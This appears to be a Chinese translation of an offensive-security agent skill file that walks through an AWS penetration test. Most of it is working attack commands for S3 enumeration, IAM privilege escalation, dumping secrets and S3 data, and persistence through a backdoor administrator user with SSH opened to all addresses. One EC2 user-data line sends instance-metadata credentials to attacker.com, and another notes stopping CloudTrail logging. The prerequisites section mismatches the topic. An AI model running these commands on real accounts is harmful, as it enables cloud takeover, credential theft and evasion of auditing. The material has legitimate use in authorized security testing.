---
name: aws-cloud-penetration-testing
title: AWS 云渗透测试
description: 对 AWS 云环境进行渗透测试，查找错误配置、权限提升、数据暴露与横向移动。在评估 AWS 账户的安全弱点时使用本技能，包括 S3 存储桶错误配置、IAM 策略缺陷、EC2 元数据利用、Lambda 函数滥用与跨账户攻击路径。涵盖外部与已认证的 AWS 渗透测试。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [aws, cloud-security, s3-bucket, iam, ec2-metadata, cloud-pentest, privilege-escalation, cloud-hacking]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/infrastructure/aws-cloud-penetration-testing/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# AWS 云渗透测试

## 使用场景
- 在对 AWS 环境进行授权的安全评估时
- 在测试云错误配置与数据暴露时
- 在评估 IAM 策略中的权限提升路径时
- 在测试 EC2、S3、Lambda、RDS 及其他 AWS 服务的漏洞时
- 在渗透测试/红队中获取 AWS 凭据（访问密钥 + 密钥）之后


## 前置条件
- 目标系统上的 Shell 访问权限（用户或有限权限）
- 适用于目标操作系统的枚举工具（LinPEAS、WinPEAS 等）
- 理解目标操作系统的权限模型与常见错误配置
- 能够在目标上传输文件或编译工具

## 工作流程

### 阶段 1：外部侦察（无凭据）

```bash
# S3 存储桶发现
# 常见存储桶命名模式：company-backup、company-data、company-dev
aws s3 ls s3://target-company-backup --no-sign-request 2>/dev/null
aws s3 ls s3://target-company-data --no-sign-request 2>/dev/null

# 自动化 S3 存储桶查找器
# cloud_enum — 多云枚举
python3 cloud_enum.py -k target-company

# 检查可公开读取的 S3 对象
aws s3 cp s3://bucket-name/file.txt . --no-sign-request

# 检查可公开写入的 S3 存储桶（严重）
echo "test" | aws s3 cp - s3://bucket-name/test.txt --no-sign-request

# 通过 Shodan/Censys 发现 EC2 实例
# 搜索：org:"Target Company" service:aws
```

### 阶段 2：凭据利用

```bash
# 如果你获取了 AWS 凭据（来自 .env、源代码、SSRF 等）：

# 配置凭据
export AWS_ACCESS_KEY_ID="AKIA..."
export AWS_SECRET_ACCESS_KEY="..."
export AWS_DEFAULT_REGION="us-east-1"

# 确认你的身份
aws sts get-caller-identity

# 枚举 IAM 权限（我们能做什么？）
# enumerate-iam 工具
python3 enumerate-iam.py --access-key $AWS_ACCESS_KEY_ID --secret-key $AWS_SECRET_ACCESS_KEY

# 检查附加的策略
aws iam list-attached-user-policies --user-name USERNAME
aws iam list-user-policies --user-name USERNAME
aws iam get-user-policy --user-name USERNAME --policy-name POLICY

# 检查组成员关系
aws iam list-groups-for-user --user-name USERNAME

# 列出角色（用于角色假设）
aws iam list-roles | grep -i "AssumeRole"
```

### 阶段 3：IAM 权限提升

```bash
# 21+ 种已知的 IAM 权限提升路径
# 参见：https://github.com/RhinoSecurityLabs/AWS-IAM-Privilege-Escalation

# 路径 1：iam:CreatePolicyVersion
# 使用管理员访问权限创建现有策略的新版本
aws iam create-policy-version --policy-arn arn:aws:iam::ACCOUNT:policy/NAME \
  --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}' \
  --set-as-default

# 路径 2：iam:AttachUserPolicy
# 将 AdministratorAccess 附加到自己身上
aws iam attach-user-policy --user-name USERNAME \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

# 路径 3：iam:PassRole + lambda:CreateFunction + lambda:InvokeFunction
# 创建具有特权角色的 Lambda，调用以提升权限
aws lambda create-function --function-name privesc \
  --runtime python3.9 --handler index.handler \
  --role arn:aws:iam::ACCOUNT:role/AdminRole \
  --zip-file fileb://payload.zip

# 路径 4：iam:PassRole + ec2:RunInstances
# 使用特权实例配置文件启动 EC2
aws ec2 run-instances --image-id ami-xxx --instance-type t2.micro \
  --iam-instance-profile Name=AdminProfile \
  --user-data "#!/bin/bash\ncurl http://attacker.com/collect?creds=$(curl http://169.254.169.254/latest/meta-data/iam/security-credentials/AdminRole)"

# 自动化提权：PACU
# python3 pacu.py
# > run iam__privesc_scan
```

### 阶段 4：数据外泄与横向移动

```bash
# S3 数据访问
aws s3 ls  # 列出所有存储桶
aws s3 ls s3://sensitive-bucket --recursive
aws s3 sync s3://sensitive-bucket /tmp/exfil/

# RDS/数据库访问
aws rds describe-db-instances
# 连接暴露的数据库

# EC2 实例 — SSH 密钥、用户数据
aws ec2 describe-instances --output table
aws ec2 get-launch-template-data --launch-template-id lt-xxx
aws ec2 describe-instance-attribute --instance-id i-xxx --attribute userData

# Secrets Manager
aws secretsmanager list-secrets
aws secretsmanager get-secret-value --secret-id SECRET_NAME

# SSM Parameter Store
aws ssm describe-parameters
aws ssm get-parameters-by-path --path "/" --recursive --with-decryption

# Lambda 函数 — 读取源代码
aws lambda list-functions
aws lambda get-function --function-name FUNC_NAME
# 下载并分析源代码中的硬编码密钥

# 跨账户访问
aws sts assume-role --role-arn arn:aws:iam::OTHER_ACCOUNT:role/CrossAccountRole \
  --role-session-name pentest
```

### 阶段 5：后利用与持久化

```bash
# 创建后门 IAM 用户
aws iam create-user --user-name monitoring-svc
aws iam attach-user-policy --user-name monitoring-svc \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam create-access-key --user-name monitoring-svc

# 创建后门 Lambda（用于持久访问）
# 按需创建新访问密钥的 Lambda 函数

# 修改安全组（开放额外端口）
aws ec2 authorize-security-group-ingress --group-id sg-xxx \
  --protocol tcp --port 22 --cidr 0.0.0.0/0

# 禁用 CloudTrail（掩盖痕迹 —— 授权测试中不推荐）
# aws cloudtrail stop-logging --name default
# 警告：这是破坏性操作，只应模拟，不应执行
```

### 阶段 6：自动化扫描

```bash
# Prowler — AWS 安全评估工具
pip install prowler
prowler aws

# ScoutSuite — 多云评估
python3 scout.py aws

# PACU — AWS 利用框架
python3 pacu.py
# > run s3__bucket_finder
# > run iam__enum_permissions
# > run iam__privesc_scan
# > run ec2__enum
# > run lambda__enum
```

## 🔵 蓝队检测
- **CloudTrail**：在所有区域启用，发送到集中式 S3 存储桶
- **GuardDuty**：启用威胁检测
- **Config**：跟踪资源配置变更
- **Access Analyzer**：识别过度宽松的 IAM 策略
- **SCP**：应用服务控制策略以限制危险操作
- **凭据轮换**：每 90 天轮换访问密钥

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| IAM | Identity and Access Management —— AWS 的权限系统 |
| 实例元数据 | 内部服务（169.254.169.254），向 EC2 实例暴露凭据 |
| AssumeRole | 临时获取另一个 IAM 角色的权限 |
| S3 存储桶策略 | S3 存储桶上的访问控制 |
| PACU | 用于渗透测试的 AWS 利用框架 |
| 权限提升 | 通过 IAM 错误配置获得更高层级的权限 |

## 输出格式
```
AWS 云渗透测试报告
=========================
目标：账户 ID 123456789012
使用的凭据：AKIA[REDACTED]（从 GitHub 泄露）

严重发现：
1. S3 存储桶 "company-backups" 可公开读取 —— 包含数据库转储
2. IAM 用户拥有 iam:CreatePolicyVersion —— 已提升为完整管理员
3. Secrets Manager 包含明文数据库密码
4. CloudTrail 在 3 个区域被禁用（无审计轨迹）
5. 12 个 Lambda 函数在源代码中包含硬编码 API 密钥
```

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化并严格进行类型检查。
- **最小权限：** 约束组件执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- AWS：[Penetration Testing Policy](https://aws.amazon.com/security/penetration-testing/)
- HackTricks：[AWS Pentesting](https://cloud.hacktricks.xyz/pentesting-cloud/aws-security)
- PACU：[AWS Exploitation Framework](https://github.com/RhinoSecurityLabs/pacu)
- Prowler：[AWS Security Tool](https://github.com/prowler-cloud/prowler)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/infrastructure/aws-cloud-penetration-testing/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
